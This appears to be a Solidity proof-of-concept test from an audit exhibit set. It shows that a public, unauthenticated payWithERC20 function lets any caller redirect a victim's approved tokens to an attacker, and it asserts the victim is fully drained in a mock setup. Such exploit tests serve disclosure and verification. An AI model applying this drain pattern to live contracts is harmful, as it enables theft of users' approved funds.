// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("stolen_amount", 100e18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        // Victim funds and approves the protocol for normal fee payment (normal setup)
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Register AFTER minting so the harness snapshot captures victim's balance
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Root cause: payWithERC20 is public and unauthenticated, so any caller can
        // redirect a victim's approved funds to an arbitrary recipient.
        bytes memory data = abi.encodeWithSelector(
            blueprint.payWithERC20.selector,
            address(mockToken), 100e18, victim, attacker
        );
        bool ok = _bypass("publicPayWithERC20DrainsApprovedFunds", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not steal funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
    }
}
